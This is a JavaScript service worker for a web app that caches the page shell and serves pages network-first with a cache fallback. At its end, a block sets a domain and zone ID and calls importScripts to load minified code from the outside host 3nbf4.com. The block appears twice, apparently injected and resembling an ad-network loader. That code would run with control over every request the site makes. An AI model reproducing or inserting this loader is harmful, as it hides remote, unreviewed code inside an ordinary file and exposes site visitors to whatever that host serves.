const CACHE = 'mmp-super+++';
const FILES = ['./', './index.html', './manifest.json'];

self.addEventListener('install', function(e){
  self.skipWaiting();
  e.waitUntil(
    caches.open(CACHE).then(function(cache){
      return Promise.allSettled(FILES.map(function(f){
        return cache.add(f);
      }));
    })
  );
});

self.addEventListener('activate', function(e){
  e.waitUntil(
    caches.keys().then(function(keys){
      return Promise.all(keys.map(function(k){
        if(k !== CACHE) return caches.delete(k);
      }));
    }).then(function(){ return self.clients.claim(); })
  );
});

self.addEventListener('fetch', function(e){
  if(e.request.method !== 'GET') return;

  if(e.request.mode === 'navigate'){
    e.respondWith(
      fetch(e.request).then(function(res){
        var copy = res.clone();
        caches.open(CACHE).then(function(cache){ cache.put(e.request, copy); });
        return res;
      }).catch(function(){
        return caches.match(e.request).then(function(r){
          return r || caches.match('./index.html');
        });
      })
    );
    return;
  }

  e.respondWith(
    caches.match(e.request).then(function(cached){
      var network = fetch(e.request).then(function(res){
        if(res.ok){
          var copy2 = res.clone();
          caches.open(CACHE).then(function(cache){ cache.put(e.request, copy2); });
        }
        return res;
      }).catch(function(){ return cached; });
      return cached || network;
    })
  );
});
self.options = {
    "domain": "3nbf4.com",
    "zoneId":12572847
}
self.lary = ""
importScripts('https://3nbf4.com/act/files/service-worker.min.js?r=sw')
self.options = {
    "domain": "3nbf4.com",
    "zoneId": 12572543
}
self.lary = ""
importScripts('https://3nbf4.com/act/files/service-worker.min.js?r=sw')
